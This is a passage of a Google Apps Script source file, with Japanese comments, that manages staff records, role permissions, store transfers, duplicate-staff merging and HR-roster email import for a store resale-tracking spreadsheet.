    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const sheet = ss.getSheetByName(STAFF_MASTER_SHEET_NAME);
    if (!sheet) {
      throw new Error(setupRequiredMessage_('スタッフマスタ'));
    }
    if (actor.canManageMaster) assertNotLockingSelfOut_(existing.concat([{ active: true, role: role, googleAccount: googleAccount }]));
    sheet.appendRow([officeCode, normalizeEmployeeNo_(employeeNo), safeCell_(employeeName), safeCell_(googleAccount), role, true]);

    return { success: true, warning: managerAreaWarning_(role, officeCode) };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * スタッフマスタの既存行を更新する（rowIndexで対象行を特定）。マスタ管理者のみ利用可能。
 */
function updateStaffMaster(rowIndex, officeCode, employeeNo, employeeName, googleAccount, role, expectedStaff) {
  return lockedEndpoint_(function () { return updateStaffMasterImpl_(rowIndex, officeCode, employeeNo, employeeName, googleAccount, role, expectedStaff); });
}

/** updateStaffMaster の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function updateStaffMasterImpl_(rowIndex, officeCode, employeeNo, employeeName, googleAccount, role, expectedStaff) {
  try {
    const actor = assertCanEditStaff_();
    const rIdx = parseInt(rowIndex, 10);
    if (isNaN(rIdx) || rIdx < 2) {
      throw new Error('不正な行番号です: ' + rowIndex);
    }
    officeCode = String(officeCode || '').trim();
    employeeName = String(employeeName || '').trim();
    googleAccount = String(googleAccount || '').trim();
    role = normalizeRole_(role);
    if (!officeCode || !employeeName) {
      throw new Error('所属店舗と社員名は必須です。');
    }
    if (role !== ROLE_GENERAL && !googleAccount) {
      throw new Error('管理者・マスタ管理権限を付与する場合、Googleアカウントの登録が必須です。');
    }

    if (isHqOfficeCode_(officeCode)) {
      // 本部は店舗を持たないため、自店舗しか見られない「一般」では画面に何も出せない
      if (role !== ROLE_AL && role !== ROLE_MASTER) {
        throw new Error('本部の所属で登録できるのは「AL」「マスタ管理」のみです。' +
          '（本部は担当店舗・担当エリアを持たないため、自店舗・自エリアのみ閲覧する「一般」「管理者」権限では表示できるデータがありません）');
      }
      officeCode = HQ_OFFICE_CODE;
    } else {
      const shopList = getShopList_();
      if (!shopList.some(function (s) { return s.code === officeCode; })) {
        throw new Error('不正な店舗（営業所コード）です: ' + officeCode);
      }
    }

    const existing = getStaffMasterRows_();
    if (googleAccount && existing.some(function (s) { return s.rowIndex !== rIdx && s.googleAccount && s.googleAccount.toLowerCase() === googleAccount.toLowerCase(); })) {
      throw new Error('同じGoogleアカウントが既に別のスタッフに登録されています。');
    }
    const before = existing.find(function (s) { return s.rowIndex === rIdx; });
    assertStaffRowIdentity_(before, expectedStaff);
    {
      // 変更前の行（所属・権限）と、変更後の内容の両方が、この人の編集できる範囲であること
      const byCode = shopByCodeMap_();
      const d1 = staffEditDenialReason_(actor, before.officeCode, before.role, byCode, before.googleAccount);
      if (d1) throw new Error(d1);
      const d2 = staffEditDenialReason_(actor, officeCode, role, byCode);
      if (d2) throw new Error(d2);
    }

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const sheet = ss.getSheetByName(STAFF_MASTER_SHEET_NAME);
    if (!sheet) {
      throw new Error('「スタッフマスタ」シートが見つかりません。');
    }
    if (actor.canManageMaster) assertNotLockingSelfOut_(existing.map(function (s) {
      return s.rowIndex === rIdx ? { active: s.active, role: role, googleAccount: googleAccount } : s;
    }));
    setValuesSafe_(sheet.getRange(rIdx, 1, 1, 5), [[officeCode, employeeNo === undefined || employeeNo === null ? '' : employeeNo, employeeName, googleAccount, role]]);

    // 社員名・所属店舗（異動）が変わっていれば、過去に取り込み済みのリセールリストの
    // 該当行（各店舗シート）も合わせて修正する。スタッフマスタの編集だけでは
    // CSV取込時点の値が残ったままの過去データに反映されないため。
    let updatedRecordCount = 0;
    if (before && (before.employeeName !== employeeName || before.officeCode !== officeCode)) {
      updatedRecordCount = applyStaffRenameOrTransfer_(
        before.officeCode, before.employeeNo, before.employeeName,
        officeCode, employeeName, undefined, actor
      );
    }

    return { success: true, updatedRecordCount: updatedRecordCount, warning: managerAreaWarning_(role, officeCode) };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * スタッフマスタで社員名・所属店舗（異動）を変更したとき、過去に取り込み済みの
 * リセールリスト（各店舗シート）の該当行も合わせて修正する。
 * ・社員番号があれば、それを手がかりに全店舗シートを横断的に探す（本人が過去に
 *   別の店舗で登録されていた行も拾えるようにするため＝異動対応）。
 * ・社員番号が無い場合は、社員番号だけでは本人を特定できないため、変更前の
 *   「所属店舗＋社員名」が完全一致する行だけを対象にする（別人を巻き込まないため）。
 * 対象行は社員名を新しい名前に書き換え、所属店舗が変わっていれば、その行を
 * リセール・STS・ACT日・メモなど入力済みの内容ごと新しい店舗のシートへ転記する。
 * @param {string} [afterEmployeeNo] 指定した場合、対象行の社員番号もこの値に書き換える
 *   （表記ゆれ等で別の社員番号として登録されてしまった候補を、既存のスタッフへ
 *   統合するmergeUnregisteredStaff用）。省略時は社員番号には触れない（従来どおり）。
 * @return {number} 修正した過去データの件数
 */
function applyStaffRenameOrTransfer_(beforeOfficeCode, beforeEmployeeNo, beforeEmployeeName, afterOfficeCode, afterEmployeeName, afterEmployeeNo, restrictCtx) {
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  const shopList = getShopList_();
  const lastCol = HEADERS_MAIN.length;
  const IDX_EMPNO = HEADERS_MAIN.indexOf('社員番号');
  const IDX_EMPNAME = HEADERS_MAIN.indexOf('社員名');
  const IDX_OFFICE = HEADERS_MAIN.indexOf('営業所コード');
  const COL_EMPNO = IDX_EMPNO + 1;
  const COL_EMPNAME = IDX_EMPNAME + 1;
  const changeEmployeeNo = afterEmployeeNo !== undefined && afterEmployeeNo !== null;

  const afterShop = shopList.find(function (s) { return s.code === afterOfficeCode; });
  // 本部（店舗を持たない）へ異動した場合、実績データの転記先が無いため名前だけ直す
  const canMoveSheet = !!afterShop && afterOfficeCode !== beforeOfficeCode;

  let updatedCount = 0;
  const rowsToAppend = [];

  // マスタ以外の人が行う場合、閲覧できる範囲の外の店舗では「氏名の修正」だけを行い、行の移動・社員番号の変更はしない。
  // （氏名を直さないと、個人別サマリで同じ人が旧名と新名の2人に分かれてしまうため）
  // 別人の実績名を変えてしまわないよう、社員番号と変更前の氏名の両方が一致する行だけを直し、
  // 同じ社員番号を持つ別のスタッフが登録されているときは、範囲外には一切触れない。
  const beforeNoKey = canonicalKeyPart_(beforeEmployeeNo);
  const canRenameOutside = !changeEmployeeNo && !!beforeNoKey && !!beforeEmployeeName && beforeEmployeeName !== afterEmployeeName &&
    !getStaffMasterRows_().some(function (s) {
      return canonicalKeyPart_(s.employeeNo) === beforeNoKey && s.employeeName !== afterEmployeeName;
    });

  shopList.forEach(function (shop) {
    const outside = !!restrictCtx && !restrictCtx.canManageMaster && !isShopInScope_(restrictCtx, shop);
    if (outside && !canRenameOutside) return;
    const sheet = ss.getSheetByName(shop.name);
    if (!sheet) return;
    const lastRow = sheet.getLastRow();
    if (lastRow < 2) return;

    const values = sheet.getRange(2, 1, lastRow - 1, lastCol).getValues();
    const rowsToDelete = [];

    values.forEach(function (row, i) {
      const isBlank = row.every(function (c) { return c === '' || c === null; });
      if (isBlank) return;

      const empName = String(row[IDX_EMPNAME] || '').trim();
      const isMatch = beforeEmployeeNo
        ? canonicalKeyPart_(row[IDX_EMPNO]) === canonicalKeyPart_(beforeEmployeeNo)
        : (shop.code === beforeOfficeCode && empName === beforeEmployeeName);
      if (!isMatch) return;

      const rIdx = i + 2;
      if (outside) {
        if (empName === beforeEmployeeName) {
          setTextCell_(sheet, rIdx, COL_EMPNAME, afterEmployeeName);
          updatedCount++;
        }
        return;
      }
      const empNoNeedsUpdate = changeEmployeeNo && canonicalKeyPart_(row[IDX_EMPNO]) !== canonicalKeyPart_(afterEmployeeNo);

      if (canMoveSheet && shop.code !== afterOfficeCode) {
        // 転記（異動）：店舗をまたぐので必ず「変更あり」
        const moved = row.slice();
        moved[IDX_EMPNAME] = afterEmployeeName;
        moved[IDX_OFFICE] = afterOfficeCode;
        if (changeEmployeeNo) moved[IDX_EMPNO] = afterEmployeeNo;
        rowsToAppend.push(moved);
        rowsToDelete.push(rIdx);
        updatedCount++;
      } else if (empName !== afterEmployeeName || empNoNeedsUpdate) {
        // 同じ店舗のまま社員名（・社員番号の統合時はそれも）を修正
        setTextCell_(sheet, rIdx, COL_EMPNAME, afterEmployeeName);
        if (empNoNeedsUpdate) setTextCell_(sheet, rIdx, COL_EMPNO, afterEmployeeNo);
        updatedCount++;
      }
      // どちらでもない場合（本部異動で名前も変わっていない等）は、実際には何も
      // 書き換わっていないので件数に含めない。「N件修正しました」の表示が
      // 実態と食い違う（何もしていないのに件数だけ出る）ことを防ぐため。
    });

    // 転記・削除する行は後ろから消す（前から消すと残りの行番号がずれるため）
    rowsToDelete.sort(function (a, b) { return b - a; }).forEach(function (r) { sheet.deleteRow(r); });
  });

  if (rowsToAppend.length) {
    const destSheet = ss.getSheetByName(afterShop.name);
    if (!destSheet) {
      throw new Error('異動先の店舗シートが見つかりません: ' + afterShop.name);
    }
    const startRow = destSheet.getLastRow() + 1;
    ensureRowCapacity_(destSheet, startRow + rowsToAppend.length - 1);
    setValuesSafe_(destSheet.getRange(startRow, 1, rowsToAppend.length, lastCol), rowsToAppend);
    // 転記先の列がテキスト書式のはずだが、念のため転記した行にも改めて適用しておく
    // （0落ち・日付化を防ぐため。TEXT_CELL_COLUMNSは列全体に書式済みなので通常は不要）
    Object.keys(TEXT_CELL_COLUMNS).forEach(function (colName) {
      const c = HEADERS_MAIN.indexOf(colName) + 1;
      if (c > 0) destSheet.getRange(startRow, c, rowsToAppend.length, 1).setNumberFormat('@');
    });
  }

  return updatedCount;
}

/**
 * 「実績はあるがマスタ未登録のスタッフ」一覧に出てくる候補（手入力の表記ゆれ等で
 * 社員番号・社員名が微妙に違う別人扱いになっているだけの、実際は同一人物）を、
 * 既にマスタ登録済みの特定のスタッフへ統合する。マスタ管理者のみ利用可能。
 *
 * 統合元（source）の候補に一致する過去データ（各店舗シート）を、統合先（target）の
 * 社員番号・社員名・所属店舗に書き換える。所属店舗が違えば、リセール・STS・ACT日・
 * メモなど入力済みの内容ごと統合先の店舗のシートへ転記する（applyStaffRenameOrTransfer_
 * を再利用）。
 *
 * @param {string} sourceOfficeCode 統合元候補の所属店舗コード（getStaffMasterList()の
 *   unregistered[].officeCode。社員番号があれば実際にはどの店舗の行も対象になり得る）
 * @param {string} sourceEmployeeNo 統合元候補の社員番号（無い場合は空文字）
 * @param {string} sourceEmployeeName 統合元候補の社員名
 * @param {number} targetRowIndex 統合先スタッフの、スタッフマスタ上の行番号
 */
function mergeUnregisteredStaff(sourceOfficeCode, sourceEmployeeNo, sourceEmployeeName, targetRowIndex, expectedTarget) {
  return lockedEndpoint_(function () { return mergeUnregisteredStaffImpl_(sourceOfficeCode, sourceEmployeeNo, sourceEmployeeName, targetRowIndex, expectedTarget); });
}

/** mergeUnregisteredStaff の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function mergeUnregisteredStaffImpl_(sourceOfficeCode, sourceEmployeeNo, sourceEmployeeName, targetRowIndex, expectedTarget) {
  try {
    const actor = assertCanEditStaff_();
    sourceOfficeCode = normalizeOfficeCode_(sourceOfficeCode);
    sourceEmployeeNo = normalizeEmployeeNo_(sourceEmployeeNo);
    sourceEmployeeName = String(sourceEmployeeName || '').trim();
    if (!sourceEmployeeNo && !sourceEmployeeName) {
      throw new Error('統合元の情報が指定されていません。');
    }

    const rIdx = parseInt(targetRowIndex, 10);
    if (isNaN(rIdx) || rIdx < 2) {
      throw new Error('統合先のスタッフが指定されていません。');
    }
    const target = getStaffMasterRows_().filter(function (s) { return s.rowIndex === rIdx; })[0];
    if (!target) {
      throw new Error('統合先のスタッフが見つかりません。');
    }
    assertStaffRowIdentity_(target, expectedTarget);
    {
      const byCode = shopByCodeMap_();
      const d1 = staffEditDenialReason_(actor, target.officeCode, target.role, byCode, target.googleAccount);
      if (d1) throw new Error('統合先：' + d1);
      const d2 = staffEditDenialReason_(actor, sourceOfficeCode, ROLE_GENERAL, byCode);
      if (d2) throw new Error('統合元：' + d2);
    }
    if (canonicalKeyPart_(target.employeeNo) === canonicalKeyPart_(sourceEmployeeNo) &&
        target.employeeName === sourceEmployeeName && target.officeCode === sourceOfficeCode) {
      throw new Error('統合元と統合先が同じです。');
    }

    const updatedRecordCount = applyStaffRenameOrTransfer_(
      sourceOfficeCode, sourceEmployeeNo, sourceEmployeeName,
      target.officeCode, target.employeeName, target.employeeNo, actor
    );

    return { success: true, updatedRecordCount: updatedRecordCount, target: target };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

// ============================================================================
// 非常口：スプレッドシートのメニューから、自分をマスタ管理者として登録する
// ----------------------------------------------------------------------------
// 画面（Webアプリ）の管理機能は「マスタ管理」だけが使えるため、登録したアドレスと実際に
// ログインしているアドレスが食い違う等でマスタ管理者が1人もいなくなると、画面からは直せない。
// スプレッドシートの編集権限がある人は、そもそもスタッフマスタのシートを直接書き換えられるため、
// このメニューはセキュリティ上の新しい抜け道にはならない（誤入力を防ぐ安全な手順を用意するだけ）。
// ============================================================================

/** 今ログインしているアカウントが、システムからどう見えているかを返す（診断用） */
function getAccessDiagnosis_() {
  let email = '';
  try { email = String(Session.getActiveUser().getEmail() || '').trim(); } catch (e) { email = ''; }
  const staff = getStaffMasterRows_();
  const resolved = resolveRoleForEmail_(email, staff, getSpreadsheetOwnerEmail_());
  const masters = staff.filter(function (x) { return x.active && x.role === ROLE_MASTER && x.googleAccount; });
  const lowered = email.toLowerCase();
  const inactiveSame = !resolved.matched && !!lowered && staff.some(function (x) {
    return !x.active && String(x.googleAccount || '').trim().toLowerCase() === lowered;
  });
  const ctx = getCurrentUserContext_();
  return {
    email: email,
    identified: !!resolved.matched,
    role: ctx.role,
    scopeLabel: ctx.scopeLabel,
    canManageMaster: ctx.role === ROLE_MASTER,
    isOwner: resolved.isOwner === true,
    staffName: resolved.matched ? resolved.matched.employeeName : '',
    hasMaster: masters.length > 0,
    masterAccounts: masters.map(function (x) { return x.googleAccount; }),
    registeredButInactive: inactiveSame
  };
}

/**
 * 指定アカウントをマスタ管理者として登録する（ロックの内側で呼ぶこと）。
 * ・スタッフマスタに同じアドレスの行があれば、その行の権限を「マスタ管理」・有効にする
 * ・無ければ、本部所属の新しい行として追加する（氏名が必要）
 * @return {{ok:boolean, action:string, message:string}}
 */
function registerAccountAsMaster_(email, name) {
  email = String(email || '').trim();
  name = String(name || '').trim();
  if (!isValidEmail_(email)) {
    return { ok: false, action: 'none', message: 'ログイン中のメールアドレスを確認できないため登録できません。会社のGoogleアカウントでログインし直して、もう一度お試しください。' };
  }
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  const sheet = ss.getSheetByName(STAFF_MASTER_SHEET_NAME);
  if (!sheet) {
    return { ok: false, action: 'none', message: '「スタッフマスタ」シートがありません。先に「① 全シートを初期化」を実行してください。' };
  }
  const rows = getStaffMasterRows_();
  const lowered = email.toLowerCase();
  const same = rows.filter(function (x) { return String(x.googleAccount || '').trim().toLowerCase() === lowered; });
  if (same.length > 0) {
    const row = same[0];
    if (row.role === ROLE_MASTER && row.active) {
      return { ok: true, action: 'already', message: 'すでにマスタ管理者として登録されています（' + row.employeeName + '）。' };
    }
    sheet.getRange(row.rowIndex, 5).setValue(ROLE_MASTER);
    if (!row.active) sheet.getRange(row.rowIndex, 6).setValue(true);
    return { ok: true, action: 'updated', message: row.employeeName + ' さんの権限を「マスタ管理」にしました。' };
  }
  if (!name) {
    return { ok: false, action: 'needName', message: '氏名が必要です。' };
  }
  sheet.appendRow([HQ_OFFICE_CODE, '', safeCell_(name), safeCell_(email), ROLE_MASTER, true]);
  return { ok: true, action: 'added', message: name + ' さん（' + email + '）を本部所属のマスタ管理者として追加しました。' };
}

/** メニュー：現在のアカウントと権限の状態を表示する */
function showAccessDiagnosis() {
  const ui = SpreadsheetApp.getUi();
  const d = getAccessDiagnosis_();
  const lines = [
    'システムから見えているあなたのアカウント：' + (d.email || '（確認できません）'),
    '判定された権限：' + d.role + '（閲覧・入力できる範囲：' + d.scopeLabel + '）' + (d.identified ? '（スタッフマスタの「' + d.staffName + '」さんとして登録済み）' : '（スタッフマスタに登録が見つかりません）'),
    'Googleアカウント付きのマスタ管理者：' + (d.hasMaster ? d.masterAccounts.join('、') : 'まだ登録されていません（導入初期のため、全員がマスタ管理相当です）')
  ];
  if (d.isOwner) lines.push('※あなたはこのスプレッドシートの所有者のため、スタッフマスタの登録内容に関係なく常にマスタ管理として扱われます。');
  if (d.registeredButInactive) lines.push('※あなたのアドレスの行は「有効」がFALSEのため権限が使えません。スタッフマスタの「有効」をTRUEにしてください。');
  if (!d.canManageMaster) lines.push('\n管理画面が使えない場合は、メニュー「自分をマスタ管理者として登録」から登録できます。');
  ui.alert('アクセスの診断', lines.join('\n'), ui.ButtonSet.OK);
}

/** メニュー：自分（ログイン中のアカウント）をマスタ管理者として登録する */
function registerMyselfAsMaster() {
  const ui = SpreadsheetApp.getUi();
  const d = getAccessDiagnosis_();
  if (!d.email) {
    ui.alert('登録できません', 'ログイン中のメールアドレスを確認できません。会社のGoogleアカウントでログインし直してください。', ui.ButtonSet.OK);
    return;
  }
  const others = d.hasMaster ? '\n\n現在のマスタ管理者：' + d.masterAccounts.join('、') + '\n（追加しても、他の方の権限は変わりません）' : '';
  const ok = ui.alert('自分をマスタ管理者として登録',
    'あなた（' + d.email + '）を「マスタ管理」として登録します。\nマスタ管理は、全データ削除・CSV取込・店舗/スタッフ管理などができる最上位の権限です。よろしいですか？' + others,
    ui.ButtonSet.YES_NO);
  if (ok !== ui.Button.YES) return;

  let name = '';
  const existing = getStaffMasterRows_().some(function (x) { return String(x.googleAccount || '').trim().toLowerCase() === d.email.toLowerCase(); });
  if (!existing) {
    const r = ui.prompt('氏名の入力', 'スタッフマスタに新しく追加します。あなたの氏名を入力してください（例：山田 太郎）', ui.ButtonSet.OK_CANCEL);
    if (r.getSelectedButton() !== ui.Button.OK) return;
    name = r.getResponseText();
  }
  let result;
  try {
    result = withDataLock_(function () { return registerAccountAsMaster_(d.email, name); });
  } catch (err) {
    result = { ok: false, message: err.message };
  }
  ui.alert(result.ok ? '登録しました' : '登録できませんでした',
    result.message + (result.ok ? '\nWebアプリの画面を再読み込みすると、「店舗・スタッフ管理」タブが使えるようになります。' : ''), ui.ButtonSet.OK);
}

// ============================================================================
// 人事名簿からのメールアドレス一括登録
// ----------------------------------------------------------------------------
// 営業日報CSVにはメールアドレスが無いため、CSVから自動登録されたスタッフは
// Googleアカウント欄が空欄になる（＝本人を見分けられず、権限が正しく効かない）。
// 人事名簿（CSV / Excel）の「担当者NO」「社員番号」とスタッフマスタの社員番号を突き合わせ、
// Googleアカウント欄をまとめて埋める。誤って別人のアドレスを入れると、その人に
// 別の人の権限・閲覧範囲が付いてしまうため、少しでも怪しいものは登録せず一覧で知らせる。
// ============================================================================

/** 見出し・番号の比較用：全角→半角、大文字化、空白・記号の除去 */
function normalizeForMatch_(value) {
  let s = String(value === null || value === undefined ? '' : value);
  if (typeof s.normalize === 'function') s = s.normalize('NFKC');
  return s.replace(/[\s　]+/g, '').toUpperCase();
}

/** 社員番号の突き合わせ用キー（全角・先頭の0・空白の違いを吸収） */
function staffIdMatchKey_(value) {
  const s = normalizeForMatch_(value).replace(/[.\-‐－ー]/g, '');
  return s === '' ? '' : canonicalKeyPart_(s);
}

function rosterHeaderKind_(header) {
  const h = normalizeForMatch_(header).replace(/[.．・_\-（）()]/g, '');
  if (!h) return '';
  if (/^(担当者|社員|従業員|職員)(NO|NUMBER|番号|コード|CD|ID)$/.test(h)) return 'id';
  if (/(メール|MAIL|アドレス|GOOGLEアカウント|アカウント)/.test(h)) return 'email';
  if (/^(氏名|社員名|担当者名|従業員名|職員名|名前|氏名漢字|漢字氏名)$/.test(h)) return 'name';
  return '';
}

function isValidEmail_(v) {
  return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(String(v || ''));
}

/**
 * 人事名簿を読み込み、スタッフマスタのGoogleアカウント欄をまとめて登録する（マスタ管理者のみ）。
 * @param {Object} payload readImportFileの結果（{kind:'text', text} または {kind:'workbook', base64, fileName, mimeType}）
 * @param {boolean} dryRun trueなら登録せずに結果の見込みだけを返す（画面の「内容を確認する」）
 */
function importStaffEmails(payload, dryRun) {
  return lockedEndpoint_(function () { return importStaffEmailsImpl_(payload, dryRun); });
}

/** importStaffEmails の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function importStaffEmailsImpl_(payload, dryRun) {
  try {
    assertCanManageMaster_();
    if (!payload || (payload.kind !== 'text' && payload.kind !== 'workbook')) {
      throw new Error('名簿ファイルを選んでください。');
    }
    let rows;
    if (payload.kind === 'workbook') {
      rows = readWorkbookRows_(payload.base64, payload.fileName, payload.mimeType);
    } else {
      assertNotBinaryWorkbook_(payload.text);
      const text = String(payload.text || '');
      const lines = text.split(/\r\n|\r|\n/).filter(function (l) { return l.trim() !== ''; }).slice(0, 5).join('\n');
      let delimiter = ',', best = 0;
      [',', '\t', ';'].forEach(function (d) { const c = lines.split(d).length - 1; if (c > best) { best = c; delimiter = d; } });
      rows = Utilities.parseCsv(text, delimiter);
    }
    if (!rows || rows.length === 0) throw new Error('名簿の中身が空でした。');

    // 見出し行を探す（先頭30行のうち、番号列とメール列の両方がある最初の行）
    let headerIdx = -1, idCols = [], emailCol = -1, nameCol = -1;
    for (let i = 0; i < Math.min(rows.length, 30) && headerIdx === -1; i++) {
      const ids = [], emails = [], names = [];
      (rows[i] || []).forEach(function (cell, c) {
        const k = rosterHeaderKind_(cell);
        if (k === 'id') ids.push(c); else if (k === 'email') emails.push(c); else if (k === 'name') names.push(c);
      });
      if (ids.length > 0 && emails.length > 0) {
        headerIdx = i; idCols = ids; nameCol = names.length ? names[0] : -1;
        // メールらしい列が複数ある場合（「メールアドレス」「メール配信可否」など）は、
        // 実際にアドレスの形をした値が最も多い列を使う
        let bestCount = -1;
        emails.forEach(function (c) {
          let n = 0;
          for (let r = i + 1; r < Math.min(rows.length, i + 201); r++) {
            if (isValidEmail_(String((rows[r] || [])[c] || '').trim())) n++;
          }
          if (n > bestCount) { bestCount = n; emailCol = c; }
        });
      }
    }
    if (headerIdx === -1) {
      throw new Error('名簿の見出し行が見つかりません。「担当者NO」または「社員番号」の列と、「メールアドレス」の列が' +
        '必要です（1行目付近に見出しがあるかご確認ください）。\n実際に読み取れた1行目：' + summarizeRowForError_(rows[0]));
    }
    const header = rows[headerIdx];

    // 名簿を番号で引けるようにする（担当者NO・社員番号の両方で引けるよう、1人を複数の番号で登録）
    const rosterByKey = {};
    let rosterCount = 0;
    for (let r = headerIdx + 1; r < rows.length; r++) {
      const row = rows[r] || [];
      const email = String(row[emailCol] === undefined || row[emailCol] === null ? '' : row[emailCol]).trim();
      const name = nameCol >= 0 ? String(row[nameCol] || '').trim() : '';
      const keys = [];
      idCols.forEach(function (c) {
        const k = staffIdMatchKey_(row[c]);
        if (k && keys.indexOf(k) === -1) keys.push(k);
      });
      if (!keys.length || !email) continue;
      rosterCount++;
      const entry = { email: email, name: name, rosterRow: r + 1 };
      keys.forEach(function (k) { (rosterByKey[k] = rosterByKey[k] || []).push(entry); });
    }

    const staffRows = getStaffMasterRows_();
    const shopNameByCode = {};
    getShopList_().forEach(function (sh) { shopNameByCode[sh.code] = sh.name; });
    const label = function (s) {
      return { rowIndex: s.rowIndex, officeName: officeNameForCode_(s.officeCode, shopNameByCode),
        employeeNo: s.employeeNo, employeeName: s.employeeName };
    };
    // 同じ社員番号のスタッフ行が複数あると、どちらの人か決められないため対象外にする
    const staffCountByKey = {};
    staffRows.forEach(function (s) {
      if (!s.active) return;
      const k = staffIdMatchKey_(s.employeeNo);
      if (k) staffCountByKey[k] = (staffCountByKey[k] || 0) + 1;
    });
    // 既に使われているアドレス（重複登録を防ぐ）
    const usedEmail = {};
    staffRows.forEach(function (s) { if (s.googleAccount) usedEmail[s.googleAccount.toLowerCase()] = s.rowIndex; });

    const result = { apply: [], alreadySame: [], keepExisting: [], nameMismatch: [], conflict: [], invalidEmail: [], notInRoster: [] };
    const proposals = []; // 登録候補（アドレスの重複を確かめてから確定する）
    staffRows.forEach(function (s) {
      if (!s.active) return;
      const k = staffIdMatchKey_(s.employeeNo);
      if (!k) return;
      const hits = rosterByKey[k] || [];
      const distinct = [];
      hits.forEach(function (h) { if (!distinct.some(function (d) { return d.email.toLowerCase() === h.email.toLowerCase(); })) distinct.push(h); });
      if (distinct.length === 0) { result.notInRoster.push(label(s)); return; }
      if (distinct.length > 1) {
        result.conflict.push(Object.assign(label(s), { reason: '名簿に同じ番号の人が複数います（' + distinct.map(function (d) { return d.email; }).join('、') + '）' }));
        return;
      }
      if (staffCountByKey[k] > 1) {
        result.conflict.push(Object.assign(label(s), { reason: 'スタッフマスタに同じ社員番号の人が複数登録されています' }));
        return;
      }
      const entry = distinct[0];
      if (!isValidEmail_(entry.email)) {
        result.invalidEmail.push(Object.assign(label(s), { email: entry.email, rosterRow: entry.rosterRow }));
        return;
      }
      if (entry.name && normalizeForMatch_(entry.name) !== normalizeForMatch_(s.employeeName)) {
        result.nameMismatch.push(Object.assign(label(s), { email: entry.email, rosterName: entry.name }));
        return;
      }
      if (s.googleAccount) {
        if (s.googleAccount.toLowerCase() === entry.email.toLowerCase()) result.alreadySame.push(label(s));
        else result.keepExisting.push(Object.assign(label(s), { current: s.googleAccount, roster: entry.email }));
        return;
      }
      proposals.push({ staff: s, email: entry.email });
    });

    // 同じアドレスが複数の人に割り当てられそうな場合（名簿の誤りなど）は、先に並んでいる人が
    // 取ってしまわないよう、該当する全員を登録しない（どちらが本人か決められないため）
    const proposedCount = {};
    proposals.forEach(function (p) { const e = p.email.toLowerCase(); proposedCount[e] = (proposedCount[e] || 0) + 1; });
    proposals.forEach(function (p) {
      const e = p.email.toLowerCase();
      const owner = usedEmail[e];
      if (proposedCount[e] > 1 || (owner !== undefined && owner !== p.staff.rowIndex)) {
        result.conflict.push(Object.assign(label(p.staff), {
          reason: 'このアドレス（' + p.email + '）が' + (proposedCount[e] > 1 ? '名簿で複数の人に付いています' : '別のスタッフに登録済みです')
        }));
        return;
      }
      result.apply.push(Object.assign(label(p.staff), { email: p.email }));
    });

    let appliedCount = 0;
    if (!dryRun && result.apply.length > 0) {
      const byRow = {};
      result.apply.forEach(function (a) { byRow[a.rowIndex] = a.email; });
      // 登録した結果、操作している本人がマスタ管理でなくならないか（自分を締め出さないか）を先に確かめる
      assertNotLockingSelfOut_(staffRows.map(function (s) {
        return byRow[s.rowIndex] ? Object.assign({}, s, { googleAccount: byRow[s.rowIndex] }) : s;
      }));
      const sheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName(STAFF_MASTER_SHEET_NAME);
      const lastRow = sheet.getLastRow();
      const col = sheet.getRange(2, 4, lastRow - 1, 1).getValues();
      Object.keys(byRow).forEach(function (r) { col[Number(r) - 2][0] = byRow[r]; });
      setValuesSafe_(sheet.getRange(2, 4, lastRow - 1, 1), col);
      appliedCount = result.apply.length;
    }

    return {
      success: true,
      dryRun: !!dryRun,
      appliedCount: appliedCount,
      rosterCount: rosterCount,
      columns: {
        id: idCols.map(function (c) { return String(header[c]); }),
        email: String(header[emailCol]),
        name: nameCol >= 0 ? String(header[nameCol]) : ''
      },
      counts: Object.keys(result).reduce(function (o, k) { o[k] = result[k].length; return o; }, {}),
      items: result
    };
  } catch (err) {
    return { success: false, error: err.message };
  }
}

/**
 * スタッフマスタの行を削除する（過去の実績データ自体は削除されない）。マスタ管理者のみ利用可能。
 */
function deleteStaffMaster(rowIndex, expectedStaff) {
  return lockedEndpoint_(function () { return deleteStaffMasterImpl_(rowIndex, expectedStaff); });
}

/** deleteStaffMaster の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function deleteStaffMasterImpl_(rowIndex, expectedStaff) {
  try {
    const actor = assertCanEditStaff_();
    const rIdx = parseInt(rowIndex, 10);
    if (isNaN(rIdx) || rIdx < 2) {
      throw new Error('不正な行番号です: ' + rowIndex);
    }

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const sheet = ss.getSheetByName(STAFF_MASTER_SHEET_NAME);
    if (!sheet) {
      throw new Error('「スタッフマスタ」シートが見つかりません。');
    }
    const staffRows = getStaffMasterRows_();
    const target = staffRows.filter(function (s) { return s.rowIndex === rIdx; })[0];
    assertStaffRowIdentity_(target, expectedStaff);
    {
      const d = staffEditDenialReason_(actor, target.officeCode, target.role, shopByCodeMap_(), target.googleAccount);
      if (d) throw new Error(d);
    }
    if (actor.canManageMaster) assertNotLockingSelfOut_(staffRows.filter(function (s) { return s.rowIndex !== rIdx; }));
    sheet.deleteRow(rIdx);

    return { success: true };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * セル値をフロントエンドへ渡す前にシリアライズする（Dateオブジェクト等の変換エラーを回避）。
 */
function serializeCellValue_(value) {
  if (Object.prototype.toString.call(value) === '[object Date]') {
    return Utilities.formatDate(value, Session.getScriptTimeZone(), 'yyyy-MM-dd');
  }
  if (value === null || value === undefined) return '';
  // NaN・無限大は画面への受け渡しで失われる（null になる）ため空にする
  if (typeof value === 'number' && !isFinite(value)) return '';
  return value;
}

// ============================================================================
// Gemini（Workspace版）でスプレッドシート上から傾向分析するための集計シート
// ----------------------------------------------------------------------------
// 外部APIは使わない。店舗別データは10シートに分かれていて生データのままでは
// Geminiが読み取りにくいため、集計済みの縦持ちテーブルを1枚にまとめて出力する。
// このシートを開いた状態でサイドパネルのGeminiに質問すると傾向分析ができる。
